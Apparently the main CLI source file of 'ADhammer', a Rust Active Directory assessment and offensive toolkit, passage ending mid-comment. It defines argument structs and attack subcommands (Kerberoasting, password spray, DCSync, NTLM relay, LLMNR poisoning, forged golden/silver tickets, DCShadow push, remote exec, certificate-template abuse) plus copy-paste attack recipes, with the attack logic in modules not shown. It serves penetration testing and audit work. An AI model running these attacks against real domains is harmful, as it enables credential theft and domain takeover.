//! ADhammer — Active Directory security assessment and offensive tradecraft in Rust.
//! Pipeline: LDAP collect → build control-path graph → run checks → score → report.

// Clippy 1.98 suggests `as_chunks::<N>()`; the wire parsers intentionally keep
// `chunks_exact(N)` next to their runtime field widths. See `adhammer_secrets`.
#![allow(unknown_lints, clippy::chunks_exact_to_as_chunks)]

use adhammer_collector::Collector;
use anyhow::{Context, Result};
use clap::{Parser, Subcommand};

// adcs_relay moved to attacks::adcs_relay in arch-1
mod attacks;
mod blackbox;
mod checks;
mod dcshadow;
mod diag;
mod doctor;
mod enums;
mod esc_registry;
mod gap_hint;
mod guided;
mod host_posture;
mod interactive;
mod poison;
mod purple;
mod recipes;
mod session;
mod setup;
mod shared_args;
mod target;
mod typed_json;
mod ui;
mod winrm;

/// WS-UX-QUICKSTART (1.5.1): zero-to-first-win recipes, shown under `adhammer --help`
/// (clap `after_help`) and printed by `adhammer --examples`. Every command uses real,
/// verified flags (LdapAuth `--url/--user`, SmbAuth `--host/--domain/--user`) so the
/// lines copy-paste and run.
const QUICKSTART: &str = "\
QUICKSTART — copy-paste recipes (swap corp.local / dc.corp.local / alice for yours)\n\
\n  Black-box (no creds) — discover + posture in one command:\n\
\n    adhammer run --domain corp.local --range 10.0.0.0/24\
\n    adhammer run --domain corp.local --range 10.0.0.0/24 --web --deep\n\
\n  Authenticated — preflight, then a full scan to an HTML report:\n\
\n    adhammer doctor --url ldaps://dc.corp.local --user alice\
\n    adhammer scan --url ldaps://dc.corp.local --user alice --out report.html\n\
\n  One attack — every finding prints its own copy-paste next command:\n\
\n    adhammer attack roast --url ldaps://dc.corp.local --user alice --kdc dc.corp.local\n\
\n  Any verb: `adhammer <verb> --help`.\n";

#[derive(Parser)]
#[command(
    name = "adhammer",
    version,
    about = "Active Directory security assessment in Rust — audit, enumerate, exploit, validate",
    after_help = QUICKSTART
)]
struct Cli {
    /// Print the copy-paste quickstart recipes (black-box, authenticated, one attack) and exit.
    #[arg(long)]
    examples: bool,

    /// 1.6.1 T8: emit the quickstart recipes as structured JSON (same content
    /// as `--examples`, typed Recipe/Step model) for tooling that walks the
    /// catalog programmatically. Mutually informative with `--examples`.
    #[arg(long)]
    examples_json: bool,

    /// Reuse the last saved session (skip setup prompts, go straight to the menu).
    #[arg(long)]
    old: bool,

    /// Don't persist the session (creds) to disk — for use on a client/engagement box.
    #[arg(long)]
    no_save: bool,

    /// Route ALL outbound TCP through a SOCKS5 pivot: `[user:pass@]host:port` (proxy-side DNS).
    /// Covers SMB, RPC/DCSync/Zerologon, LDAP, KDC, WinRM and the network sweep.
    #[arg(long, global = true, value_name = "[user:pass@]host:port")]
    socks: Option<String>,

    /// Native speed: strip the deliberate pacing — the WMI command-output
    /// read-back backoff (~8s → ~2s) and the conservative per-port scan
    /// timeouts — for operators who want raw throughput on a fast, authorized
    /// network. Safety controls that protect the target (e.g. the password-spray
    /// lockout window) are NOT affected. Also settable via `ADHAMMER_FAST=1`.
    #[arg(long, global = true)]
    fast: bool,

    /// Disable ANSI color/styling in all output (equivalent to `NO_COLOR=1`).
    /// Useful for logs, CI, and redirection. `CLICOLOR_FORCE=1` still overrides.
    #[arg(long, global = true)]
    no_color: bool,

    /// Quiet: suppress the decorative stderr chrome (spinner + progress
    /// narration) for scripting. Data on stdout and warnings/errors are NOT
    /// affected — only the human progress noise is dropped.
    #[arg(short = 'q', long, global = true)]
    quiet: bool,

    /// Force the JSON `AttackResult` envelope (the DEFAULT for attack/enum/dump). NOTE: the
    /// envelope is `{command, success, evidence}` where `evidence` is the human text output —
    /// use it for pass/fail automation, not field extraction. For fully-structured JSON use
    /// `scan --format json` or `run --json`. No effect on scan/auto/check/setup (always a report).
    #[arg(long, global = true)]
    json: bool,

    /// Force human-readable (colored) output for attack/enum/dump, which otherwise emit the JSON
    /// AttackResult envelope by default. No effect on scan/auto/check/setup (always human).
    #[arg(long, global = true)]
    text: bool,

    /// Verbosity, stackable like nmap's `-v/-vv/-vvv`: info (major steps) → debug
    /// (Kerberos hot path + sysvol/probe) → trace (per-PDU byte counts + sequence
    /// numbers). Logs carry identifiers, byte counts and etypes only — never key
    /// bytes, ticket contents or hashes. Overrides `RUST_LOG`. Full detail: `man adhammer`.
    #[arg(short = 'v', long = "verbose", global = true, action = clap::ArgAction::Count)]
    verbosity: u8,

    /// Legacy alias for `-vv`. Kept for backward compatibility. Prefer `-vv` or `--verbose --verbose`.
    #[arg(long, global = true)]
    debug: bool,

    /// Suppress the auto-verbose that the bare interactive session (`adhammer` with no
    /// subcommand) turns on by default. Useful for demos / screenshots where the
    /// StageChecklist + summary card should read cleanly without INFO narration.
    /// Has no effect when a subcommand is given — those already default to `warn`.
    #[arg(long, global = true)]
    quiet_interactive: bool,

    #[command(subcommand)]
    cmd: Option<Command>,
}

/// WS-UX-COMPLETIONS (1.5.1): `adhammer completions <shell>` prints a completion script.
#[derive(clap::Args)]
struct CompletionsArgs {
    /// Target shell: bash, zsh, fish, powershell, or elvish.
    #[arg(value_enum)]
    shell: clap_complete::Shell,
}

#[derive(Subcommand)]
enum Command {
    /// Audit: LDAP collection → control-path graph → scored checks → report. Read-only
    /// by default; `--kdc` adds an active AS-REP roasting step against roastable accounts.
    Scan(attacks::scan::ScanArgs),
    /// Read-only enumeration: SAMR/LSAT/network sweep/DNS zones/AD CS/DC posture/logon sessions/krb-users (Kerberos user enum, no LDAP creds needed).
    #[command(subcommand)]
    Enum(EnumCmd),
    /// Active attacks: roast/spray/abuse/coerce/poison/relay/RBCD/DCSync/exec/wmiexec/atexec/winrm/secretsdump/gmsa/LAPS/ESC1/icpr-esc1/ESC4/adcs-relay/golden/diamond/unpac/silver/PtT/asktgt/unconstrained/BadSuccessor/DCShadow/MSSQL/DNS/zerologon/shadowcred.
    #[command(subcommand)]
    Attack(AttackCmd),
    /// Direct Kerberos primitives (no LDAP collect): `kerb pkinit` (F1a) —
    /// pass-the-cert PKINIT with a `.key.pem` (+ optional `.crt`) → TGT ccache.
    /// Additional Kerberos verbs (`u2u-nt`, `trust-mint`, `trust-dump`) land
    /// under this group in follow-up commits.
    #[command(subcommand)]
    Kerb(attacks::kerb::KerbCmd),
    /// Offline credential recovery / decode: `creds gpp-decrypt` (F6) —
    /// MS14-025 GPP `cpassword` → plaintext. `creds kdbx-extract` (F4b) —
    /// KDBX4 protected-field decrypt given a KNOWN master password (brute
    /// forcing is out-of-tree; use `keepass2john | hashcat -m 13400`).
    #[command(subcommand)]
    Creds(attacks::creds::CredsCmd),
    /// F1b — direct LDAP primitives that bypass the collector: `ldap auth`
    /// (SASL EXTERNAL bind over LDAPS-with-client-cert). Hand-rolled rustls
    /// + minimal LDAP encoder because ldap3 does not expose a client-cert
    ///   TLS setter.
    #[command(subcommand)]
    Ldap(attacks::ldap::LdapCmd),
    /// F5 — offline LSA / LSASS credential extraction: `lsa lsass-parse
    /// <dump.dmp>`. Ships the outer minidump reader (header + stream
    /// directory + triage summary) + external-tool `[hint]` block. The
    /// per-Windows-build LSASS symbol walk lands in a follow-up.
    #[command(subcommand)]
    Lsa(attacks::lsa_offline::LsaCmd),
    /// Offline / single-purpose check runners — subset of `scan` for one taxonomy at a time.
    #[command(subcommand)]
    Check(CheckCmd),
    /// Guided: scan → validate + PoC → multi-format report bundle.
    Auto(AutoArgs),
    /// One-shot onboarding helpers: `setup krb5` writes a working krb5.conf.
    #[command(subcommand)]
    Setup(setup::SetupCmd),
    /// No-cred black-box discovery: resolve a realm's DC/KDC/GC SRV records
    /// over the hand-rolled DNS client, filtered to your authorized scope.
    Run(blackbox::RunArgs),
    /// Preflight diagnostics (zero attack surface): DNS SRV DC discovery, TCP
    /// reachability of the AD ports, and — with creds — a classified bind. Prints
    /// a ✓/✗ checklist with a named fix per failure.
    Doctor(doctor::DoctorArgs),
    /// Generate a shell completion script to stdout (bash/zsh/fish/powershell/elvish).
    /// e.g. `adhammer completions bash | sudo tee /etc/bash_completion.d/adhammer`, then
    /// TAB reveals the whole scan/enum/attack/check/dump/auto/run/doctor verb tree.
    Completions(CompletionsArgs),
    /// Render the man page (roff) to stdout: `adhammer man | sudo tee /usr/share/man/man1/adhammer.1`.
    Man,
    /// List every documented adhammer gap and the external tool to swap in
    /// (`impacket-*`, `certipy`, `pypykatz`, `rusthound-ce`, …). Each row has
    /// a `docs/GAPS.md#anchor` for the full "why not built-in + typical
    /// invocation with placeholder params" story. Emitted at gap sites at
    /// runtime as `[hint]` blocks on stderr.
    Gaps,
}

#[derive(Subcommand)]
enum CheckCmd {
    /// Run the ms-crtd ESC1-15 rule pack over pKICertificateTemplate objects
    /// collected from LDAP. Complements `scan` — no ACL walk, just the
    /// template-shape checks straight out of `ms-crtd::detect_esc`.
    Adcs(checks::adcs::CheckAdcsArgs),
    /// **1.5.2 G-D** — MS-RRP probe of `HKLM\SYSTEM\CurrentControlSet\Control\
    /// SecurityProviders\WDigest\UseLogonCredential` on a target host.
    /// Reports a Critical finding when the value is DWORD 1 (WDigest caches
    /// cleartext creds in LSASS). Requires SMB creds with remote-registry
    /// access — typically local admin.
    Wdigest(checks::wdigest::CheckWdigestArgs),
}

// CheckAdcsArgs moved to `checks::adcs` in arch-0.

// The `dump laps` / `dump gmsa` group was removed in 1.5.1 — it was a thin delegator over
// `attack laps` / `attack gmsa` (the ms-gkdi seed-key path was never wired). Use those verbs.

#[derive(Parser)]
struct AutoArgs {
    /// LDAP URL, e.g. ldaps://dc:636
    #[arg(long)]
    url: String,
    #[arg(long)]
    user: String,
    #[arg(long, default_value = "")]
    password: adhammer_core::SecretString,
    #[arg(long)]
    insecure: bool,
    /// DC host/IP for SMB/Kerberos validators (defaults to the URL host).
    #[arg(long)]
    host: Option<String>,
    /// NetBIOS domain (defaults to the collected domain).
    #[arg(long)]
    domain: Option<String>,
    /// Kerberos realm (defaults to the DNS domain, upper-cased).
    #[arg(long)]
    realm: Option<String>,
    /// KDC host (defaults to --host).
    #[arg(long)]
    kdc: Option<String>,
    /// Report output path (Markdown). Sidecar HTML / JSON / TXT files are written alongside it.
    #[arg(long, default_value = "adhammer-pentest-report.md")]
    out: String,
    /// Validate every finding without prompting (unattended).
    #[arg(long)]
    yes: bool,
    /// Skip the per-finding "Impact" attack-chain narrative in the saved report artifacts.
    /// The interactive card still shows it either way.
    #[arg(long)]
    no_impact: bool,
    /// 1.5.3 wizard bug G-2: allow a plaintext-LDAP simple bind (port 389 unencrypted).
    /// Off by default; when set, the collector's plaintext refusal is downgraded to a warning.
    #[arg(long)]
    allow_plaintext_ldap: bool,
}

#[derive(Subcommand)]
enum EnumCmd {
    /// Enumerate domain users over SAMR (SMB named pipe).
    Samr(attacks::samr::SamrArgs),
    /// Resolve a name to its SID over LSAT (\lsarpc).
    Lsa(attacks::lsa::LsaArgs),
    /// Sweep a network: live hosts, AD ports, and SMB signing (NTLM-relay targets).
    Net(enums::net::NetArgs),
    /// Enumerate AD-integrated DNS zones + records over LDAP (adidnsdump-style).
    Dns(enums::dns::DnsArgs),
    /// Enumerate enterprise CAs and probe each for ESC8 web-enrollment exposure.
    Adcs(enums::dns::DnsArgs),
    /// ESC8 web-enrollment EPA probe (opt-in, active). Tests whether the CA's HTTP(S) enrollment enforces channel binding.
    #[command(name = "esc8-epa")]
    Esc8(enums::esc8::Esc8Args),
    /// Registry-only AD CS ESC checks (ESC6/7/10/11/12/16) over MS-RRP — needs Remote Registry.
    Esc(enums::esc_registry::EscArgs),
    /// DC posture over MS-RRP + pipes: LDAP signing / channel binding + Spooler (relay/coercion enablers).
    Posture(enums::posture::PostureArgs),
    /// Enumerate a host's logon sessions over SRVSVC (\srvsvc) — session hunting (HasSession).
    Sessions(enums::sessions::SessionsArgs),
    /// Enumerate logged-on users via WKSSVC (\wkssvc) — NetrWkstaUserEnum level 1 (needs local admin).
    Wkssvc(enums::sessions::SessionsArgs),
    /// Enumerate logged-on SIDs via HKU registry enumeration over MS-RRP (often works without local admin).
    Hku(enums::sessions::SessionsArgs),
    /// Enumerate the SCCM footprint under CN=System Management (IronEye absorb) — Management
    /// Points, site codes, device MPs. An absent container is a clean result.
    Sccm(enums::sccm::SysCenterArgs),
    /// Enumerate the SCOM footprint under CN=OperationsManager (IronEye absorb), when the
    /// schema extension is present. An absent container is a clean result.
    Scom(enums::sccm::SysCenterArgs),
    /// **1.4.8-A WS-KERBRUTE.** Kerberos user enumeration via pre-auth-less AS-REQ. No LDAP
    /// creds needed — leaks user existence via KDC error codes (PRINCIPAL_UNKNOWN vs
    /// PREAUTH_REQUIRED per RFC 4120 §7.5.9). Also surfaces AS-REP-roastable accounts
    /// (DONT_REQ_PREAUTH flag) with a copy-pasteable `attack roast` command.
    #[command(name = "krb-users")]
    KrbUsers(enums::krb::KrbArgs),
    /// **1.5.0 WS-WEB-FP.** No-cred HTTP(S) fingerprint of a host's AD web
    /// surface — AD CS Web Enrollment (`/certsrv/`, the ESC8 relay tell),
    /// RD Web Access, ADFS sign-in + metadata, Exchange OWA/EWS, SCCM.
    Web(enums::web::WebArgs),
    /// **1.5.0 WS-FOUNDATION-NULLBIND.** No-cred SMB null-session SAMR user
    /// enumeration. Lists domain users/RIDs anonymously where the DC
    /// permits it; reports the box hardened when the null session is
    /// refused (2019+ default).
    Nullbind(enums::nullbind::NullbindArgs),
    /// **1.5.0 WS-BB-RPCNULL.** No-cred anonymous RPC probe (rpcclient shape):
    /// srvsvc NetSessionEnum + wkssvc user-enum + lsarpc policy over a
    /// null session. Reports which interfaces a DC exposes anonymously.
    #[command(name = "rpc-null")]
    RpcNull(enums::rpcnull::RpcNullArgs),
    /// **1.5.0 WS-BB-SHARES.** No-cred anonymous share enumeration
    /// (smbclient -L shape): srvsvc NetrShareEnum level 1 over a null
    /// session. Requires `--anon`. Lists shares a DC exposes anonymously.
    Shares(enums::shares::SharesArgs),
    /// **1.5.0 WS-BB-HOST.** Unified no-cred host posture (enum4linux-ng
    /// shape): SAMR users + srvsvc sessions/shares + wkssvc + lsarpc over
    /// ONE null session. Requires `--anon`. The single-shot anon sweep.
    Host(enums::host::HostArgs),
    /// **1.5.0 WS-SYSVOL-ANON.** No-cred SYSVOL walk for GPP cpassword
    /// (MS14-025): QUERY_DIRECTORY over a null session, decrypt any
    /// cpassword with the public MS key. Requires `--anon`; `--dump` to
    /// write recovered plaintext to a 0600 artifact.
    Sysvol(enums::sysvol::SysvolArgs),
    /// **1.5.2 H-F** — no-cred anonymous RootDSE fingerprint over LDAP (AD serves
    /// it anonymously by design). Reports the realm short-name, DC account,
    /// naming contexts, SASL mechs, functional levels, and sync state without
    /// any credentials. First-touch companion to `doctor`.
    LdapInfo(enums::ldap_info::LdapInfoArgs),
    /// **1.5.2 Stream 7** — no-cred anonymous LDAP user enumeration. Runs an
    /// anonymous subtree search for `(objectClass=user)` and dumps
    /// sAMAccountName + UAC + description. Fails clean with a hint when the
    /// DC (correctly) hides user objects from anonymous bind; the modern
    /// default. Requires `--anon`.
    #[command(name = "ldap-users")]
    LdapUsers(enums::ldap_users::LdapUsersArgs),
    /// **1.5.2 G-E** — bundled TCP probes for anonymous NON-SMB service
    /// exposure: rsync 873 module list, FTP 21 `USER anonymous`, TFTP 69
    /// (UDP probe deferred). SMB null-session is `enum nullbind` / `enum
    /// host --anon`; this verb is the not-SMB set.
    AnonServices(enums::anon_services::AnonServicesArgs),
}

// SessionsArgs moved to `enums::sessions` in arch-0.

// PostureArgs moved to `enums::posture` in arch-0.

// ZerologonArgs moved to `attacks::zerologon` in arch-0.

// EscArgs moved to `enums::esc_registry` in arch-0.

// NetArgs moved to `enums::net` in arch-0.

#[derive(Subcommand)]
enum AttackCmd {
    /// Kerberos AS-REP roast + Kerberoast (RC4/AES hashcat output).
    Roast(attacks::scan::ScanArgs),
    /// Kerberos password spray / user enumeration.
    Spray(attacks::spray::SprayArgs),
    /// LDAP abuse: add-spn / add-member / set-password / add-keycred / write-rbcd /
    /// write-owner / write-dacl / set-primary-group / gpo-link-modify / allowed-to-act.
    /// PREVIEWS by default (prints the payload, no LDAP modify); pass `--commit` to write.
    Abuse(attacks::abuse::AbuseArgs),
    /// Coerce the DC to authenticate to a listener (PetitPotam / MS-EFSR).
    Coerce(attacks::coerce::CoerceArgs),
    /// Zerologon (CVE-2020-1472) SAFE detection over MS-NRPC — never resets the machine password.
    Zerologon(attacks::zerologon::ZerologonArgs),
    /// RBCD: S4U2Self + S4U2Proxy to impersonate a user to a target service.
    Rbcd(attacks::rbcd::RbcdArgs),
    /// Constrained delegation abuse: same S4U2Self+S4U2Proxy chain via a `msDS-AllowedToDelegateTo`
    /// account with protocol transition (impersonate any user to the allowed service).
    Constrained(attacks::rbcd::RbcdArgs),
    /// Ask-TGT: get a TGT with a password and write a reusable ccache (Kerberos `-k` workflows).
    Asktgt(attacks::asktgt::AsktgtArgs),
    /// pre-Windows-2000 computer-account default-password check (Kerberos AS-REQ).
    Pre2k(attacks::pre2k::Pre2kArgs),
    /// DCSync: replicate a target's secrets via DRSUAPI over a sealed RPC channel.
    Dcsync(attacks::dcsync::DcsyncArgs),
    /// Capture NetNTLMv2 from coerced/poisoned victims (SMB listener → hashcat -m 5600).
    Capture(CaptureArgs),
    /// Poison LLMNR + NBT-NS name resolution to lure victims to us (pair with `capture`).
    Poison(PoisonArgs),
    /// NTLM relay: SMB victim → LDAP/RBCD/AD CS Web (ESC8)/ICPR (ESC11). Pick with --target.
    Relay(attacks::relay::RelayArgs),
    /// Remote command execution as LocalSystem over SVCCTL (psexec-style service create/run/delete).
    Exec(attacks::exec_pack::ExecArgs),
    /// Remote command execution as LocalSystem over TSCH (atexec-style scheduled task).
    Atexec(attacks::exec_pack::ExecArgs),
    /// Remote command execution over WMI (DCOM → Win32_Process.Create), output captured over C$.
    Wmiexec(attacks::exec_pack::ExecArgs),
    /// Local secretsdump: reg-save SYSTEM+SAM, pull over C$, decrypt local NT hashes offline.
    Secretsdump(attacks::secretsdump::SecretsdumpArgs),
    /// **[SCAFFOLDING]** 1.5.2 Task R — standalone SMB→LDAP NTLM relay listener.
    /// Binds TCP :445 (or a chosen port) and logs the first incoming SMB2/NTLMSSP
    /// frame from a coerced peer. Complements `attack coerce --listener <us>`
    /// for pipeline rehearsal. The end-to-end forward-to-LDAP path (SMB2-*server*
    /// primitives + NTLMSSP frame relay + post-auth chain) lands when the
    /// `smb2-client` sibling grows a server side. Hidden from `--help` until
    /// the forward path is live.
    #[command(hide = true)]
    RelayListen(attacks::relay_listen::RelayListenArgs),
    /// **[SCAFFOLDING]** 1.5.2 Task Q — offline NTDS.dit domain-secrets extraction.
    /// Validates the ESE file header + confirms the paired SYSTEM hive is readable,
    /// then emits a `[hint]` block pointing at `impacket-secretsdump -ntds ... LOCAL`
    /// with your captured paths pre-substituted. The pure-Rust `datatable` ROW walk
    /// (ese-parser 0.2 upstream) lands in a follow-up. Same staging pattern as
    /// F5 `lsa lsass-parse`. Hidden from `--help` until the row walk is live.
    #[command(hide = true)]
    NtdsOffline(attacks::ntds_offline::NtdsOfflineArgs),
    /// Read a gMSA managed password over LDAP → NT hash (for accounts you may retrieve).
    Gmsa(attacks::gmsa::GmsaArgs),
    /// Read LAPS local-admin passwords (ms-Mcs-AdmPwd / msLAPS-Password) over LDAPS.
    Laps(attacks::laps::LapsArgs),
    /// Execute a command over WinRM (WS-Man, 5985/HTTP, NTLM + message encryption).
    Winrm(attacks::winrm_exec::WinrmArgs),
    /// AD CS ESC1: enroll a client-auth cert with a spoofed UPN SAN on a vuln template.
    Esc1(attacks::esc1::Esc1Args),
    /// ESC1 request marshaled via `ms-icpr`: build a CSR with an
    /// attacker-supplied UPN SAN and marshal the `CertServerRequest` opnum.
    /// Sealed `\PIPE\cert` transport is not wired in this build — the command
    /// runs offline preflight + emits the marshaled bytes so the wire can be
    /// verified before a live submission.
    #[command(name = "icpr-esc1")]
    IcprEsc1(attacks::icpr_esc1::IcprEsc1Args),
    /// Golden ticket: forge a TGT for any identity with the krbtgt AES256 key (from `dcsync krbtgt`).
    Golden(attacks::golden::GoldenArgs),
    /// **1.4.8-A WS-DIAMOND-TICKET.** Diamond ticket — like Golden but inherits real
    /// timestamps + cname from a legitimate TGT, only PAC groups/SIDs attacker-chosen.
    /// Harder to detect than Golden (no anomalous 10-year validity IOC).
    Diamond(attacks::diamond::DiamondArgs),
    /// **1.4.8-A WS-UNPAC-PKINIT.** PKINIT with a cert, extract the NT hash of the
    /// impersonated principal from the AS-REP's PAC_CREDENTIAL_INFO padata (MS-PAC §2.6).
    /// Chains into `attack overpass` / `attack ptt` for pass-the-hash.
    Unpac(attacks::unpac::UnpacArgs),
    /// **1.4.8-B WS-DPAPI-MASTER-KEY.** Offline classic-DPAPI masterkey decryption.
    /// Given a masterkey file (from `%APPDATA%\Microsoft\Protect\<SID>\<GUID>`)
    /// and a password (or pre-derived pwdkey), returns the 64-byte AES256 master key
    /// that unlocks every `CryptProtectData` blob owned by that SID (Chrome cookies,
    /// Wi-Fi / RDP / VPN creds, Credentials vault). Byte-oracle-validated on Server
    /// 2025 (Protected-Users path, SHA512 + AES256). Runs `dpapi_offline::unlock_masterkey`
    /// which tries standalone SHA1 → domain MD4 → PBKDF2-SHA256 automatically.
    #[command(name = "dpapi-master-key")]
    DpapiMasterKey(attacks::dpapi_mk::DpapiMkArgs),
    /// Silver ticket: forge a service ticket (TGS) for an SPN with the service account's AES256 key.
    Silver(attacks::silver::SilverArgs),
    /// Pass-the-ticket (PtT): forge golden/silver → get a service ticket → Kerberos AP-REQ over
    /// SMB → authenticate (and optionally run a command as the impersonated identity).
    ///
    /// **Rename from `pth`.** The `pth` subcommand still resolves as an alias for one release
    /// but emits a deprecation warning at runtime. The industry PTH acronym means
    /// *pass-the-hash*; `attack ptt` describes what this actually is.
    #[command(name = "ptt", visible_alias = "pth")]
    Ptt(attacks::ptt::PthArgs),
    /// Find `TRUSTED_FOR_DELEGATION` hosts (non-DC) — unconstrained-delegation abuse targets.
    Unconstrained(attacks::scan::ScanArgs),
    /// BadSuccessor (Server 2025 dMSA) — create a delegated MSA that succeeds a chosen victim.
    Badsuccessor(attacks::badsuccessor::BadsuccessorArgs),
    /// ESC4 — write a certificate template's attributes to make it ESC1-vulnerable.
    Esc4(attacks::esc4::Esc4Args),
    /// AD CS ESC17 — enroll a server-auth cert with an attacker-chosen dNSName SAN on an
    /// enrollee-supplies-subject Server-Authentication template (TLS-service impersonation, e.g. WSUS).
    Esc17(attacks::esc17::Esc17Args),
    /// AD CS ESC12 — offline cert forge: given a recovered CA cert + key, mint a client-auth cert
    /// for any principal (certipy-forge equivalent; feeds `attack unpac` / `attack ptt`).
    Forge(attacks::forge::ForgeArgs),
    /// Shadow Credentials — thin alias over `attack abuse --action add-keycred` / `pkinit`.
    Shadowcred(attacks::shadowcred::ShadowcredArgs),
    /// DCShadow — default: enumerate DCSync-capable principals. `--prep <name>` registers a rogue
    /// nTDSDSA (LDAP path, ≤ Server 2016 only) or `--drsuapi --prep <name>` (DRSUAPI path, works
    /// on 2019+). `--cleanup <name>` removes it (works on any version). `--drsuapi --push` fires
    /// the full DCShadow modify against a target object.
    Dcshadow(Box<DcshadowArgs>),
    /// MSSQL — optional `mssql` build feature; TDS 7.4 over NTLM. Runs SQL (common:
    /// `EXEC xp_cmdshell 'whoami'`), optionally after a comma-separated `--execute-as`
    /// chain that pushes `EXECUTE AS LOGIN='<name>'` frames (LIFO) and unwinds them
    /// with `REVERT` on both success and error paths.
    Mssql(attacks::mssql::MssqlArgs),
    /// ADIDNS record write (IronEye absorb) — add / modify / tombstone / delete an A record
    /// in the `DomainDnsZones` (or `--forest ForestDnsZones`) partition. `--dry-run` is
    /// default-safe; the DNS_RPC_RECORD wire blob reuses `adhammer_collector::dns_record`.
    Dns(attacks::dns::DnsArgs),
}

#[derive(Parser)]
struct DcshadowArgs {
    #[command(flatten)]
    scan: attacks::scan::ScanArgs,
    /// Register a rogue nTDSDSA with this CN. Without `--drsuapi` this uses the LDAP path
    /// (dead on Server 2019+ per system-owned attribute hardening — ≤ 2016 only). With
    /// `--drsuapi` it uses `IDL_DRSAddEntry` (opnum 17), which works on 2019/2022/2025.
    /// Idempotent: rerunning with the same name after a partial failure is safe.
    #[arg(long)]
    prep: Option<String>,
    /// Remove a rogue nTDSDSA previously created with `--prep`. Uses LDAP delete, which
    /// works on any Server version (the 2019+ hardening only blocks *adds* of system-owned
    /// attributes, not deletes of objects we already own). NoSuchObject is swallowed.
    #[arg(long)]
    cleanup: Option<String>,
    /// AD site name for --prep / --cleanup [default: Default-First-Site-Name].
    #[arg(long, default_value = "Default-First-Site-Name")]
    site: String,
    /// Use the DRSUAPI code path (works on Server 2019/2022/2025). Combines with `--prep`
    /// (registers the rogue nTDSDSA via `IDL_DRSAddEntry`) and `--push` (fires the full
    /// modification via `IDL_DRSReplicaAdd` + a second `IDL_DRSAddEntry`).
    #[arg(long)]
    drsuapi: bool,
    /// Fire the full DCShadow push: schedule a replication link from the rogue DSA, then
    /// AddEntry a modification against `--target`. Requires `--drsuapi`, `--target`, `--attr`,
    /// `--value`, and `--rogue-dsa` (the DNS name of the rogue DSA registered by a prior
    /// `--drsuapi --prep`).
    #[arg(long)]
    push: bool,
    /// DRSUAPI target host (DNS name or IP of the DC). Required when `--drsuapi` is set.
    #[arg(long)]
    drs_host: Option<String>,
    /// DRSUAPI NetBIOS domain (e.g. `CORP`). Required when `--drsuapi` is set.
    #[arg(long)]
    drs_domain: Option<String>,
    /// DN of the object to modify (push only). Example: `CN=lowuser,CN=Users,DC=corp,DC=local`.
    #[arg(long)]
    target: Option<String>,
    /// DRSUAPI ATTRTYP of the attribute to modify (push only). Common values:
    /// 0x000d (description), 0x000e (displayName), 0x0009_005a (unicodePwd).
    #[arg(long)]
    attr: Option<String>,
    /// Raw value to set (push only). Encoded UTF-8 for string attributes; use `--value-hex`
    /// for binary values.
    #[arg(long)]
    value: Option<String>,
    /// Hex-encoded raw value (push only). Alternative to `--value` for binary attributes.
    #[arg(long)]
    value_hex: Option<String>,
    /// DNS name of the rogue DSA registered by a prior `--drsuapi --prep` (push only).
    /// The target DC will pull replication from this address.
    #[arg(long)]
    rogue_dsa: Option<String>,
}

// PthArgs moved to attacks::ptt in arch-0.

// SilverArgs moved to attacks::silver in arch-0.

// GoldenArgs moved to attacks::golden in arch-0.

// EscVariant + IcprEsc1Args moved to attacks::icpr_esc1 in arch-0.

// Esc1Args moved to attacks::esc1 in arch-0.

// GmsaArgs moved to attacks::gmsa in arch-0.

// LapsArgs moved to attacks::laps in arch-0.

// DnsArgs moved to `enums::dns` in arch-0.

// WinrmArgs moved to attacks::winrm_exec in arch-0.

// SecretsdumpArgs moved to attacks::secretsdump in arch-0.

// ExecArgs moved to attacks::exec_pack in arch-0.

// RelayTarget + RelayArgs moved to attacks::relay in arch-0.

#[derive(Parser)]
struct PoisonArgs {
    /// Our IP to hand out for every poisoned name (where `attack capture` listens)
    #[arg(long)]
    spoof_ip: std::net::Ipv4Addr,
}

#[derive(Parser)]
struct CaptureArgs {
    /// Address to listen on, e.g. 0.0.0.0:445 (needs privilege for 445)
    #[arg(long, default_value = "0.0.0.0:445")]
    listen: String,
}

// DcsyncArgs moved to attacks::dcsync in arch-0.

// AsktgtArgs moved to `attacks::asktgt` in arch-0.

// BadsuccessorArgs moved to `attacks::badsuccessor` in arch-0.

// Esc4Args moved to `attacks::esc4` in arch-0.

// ShadowcredArgs moved to attacks::shadowcred in arch-0.

// RbcdArgs moved to attacks::rbcd in arch-0.

// CoercePipe moved to attacks::coerce in arch-0.

// CoerceArgs moved to attacks::coerce in arch-0.

// AbuseAction moved to attacks::abuse in arch-0.

// AbuseArgs moved to attacks::abuse in arch-0.

// SprayArgs moved to `attacks::spray` in arch-0.

// LsaArgs moved to attacks::lsa in arch-0.

// SamrArgs moved to attacks::samr in arch-0.

// ScanArgs + `config(&ScanArgs)` moved to `attacks::scan` in arch-0.

/// Enable ANSI colors + UTF-8 glyph output on legacy Windows consoles (cmd.exe, Windows
/// PowerShell / conhost). Windows Terminal negotiates VT itself, but conhost does not — without
/// this, `ui.rs`'s SGR codes and box/braille glyphs render as literal `←[1m` garbage, and the
/// "beautiful report" looks broken. Hand-rolled kernel32 FFI so the CLI needs no `windows-sys`
/// dependency. No-op off Windows and on redirected (non-console) streams.
#[cfg(windows)]
fn enable_windows_console() {
    const STD_OUTPUT_HANDLE: u32 = -11i32 as u32;
    const STD_ERROR_HANDLE: u32 = -12i32 as u32;
    const ENABLE_VIRTUAL_TERMINAL_PROCESSING: u32 = 0x0004;
    const CP_UTF8: u32 = 65001;
    #[link(name = "kernel32")]
    extern "system" {
        fn GetStdHandle(nstdhandle: u32) -> *mut core::ffi::c_void;
        fn GetConsoleMode(handle: *mut core::ffi::c_void, mode: *mut u32) -> i32;
        fn SetConsoleMode(handle: *mut core::ffi::c_void, mode: u32) -> i32;
        fn SetConsoleOutputCP(codepage: u32) -> i32;
    }
    // SAFETY: standard kernel32 console calls; the handle comes straight from GetStdHandle and we
    // only widen the existing mode. On a redirected stream GetConsoleMode fails and we skip it.
    unsafe {
        SetConsoleOutputCP(CP_UTF8);
        for h in [STD_OUTPUT_HANDLE, STD_ERROR_HANDLE] {
            let handle = GetStdHandle(h);
            let mut mode = 0u32;
            if GetConsoleMode(handle, &mut mode) != 0 {
                SetConsoleMode(handle, mode | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
            }
        }
    }
}
#[cfg(not(windows))]
fn enable_windows_console() {}

/// Build the tracing-subscriber env filter honoring nmap-style stackable verbosity flags.
/// - `-v` (or `--verbose`) = info: adhammer + own crates at `info`, protocol at `warn`.
/// - `-vv` (or `--debug` legacy alias, or `--verbose --verbose`) = debug: info PLUS
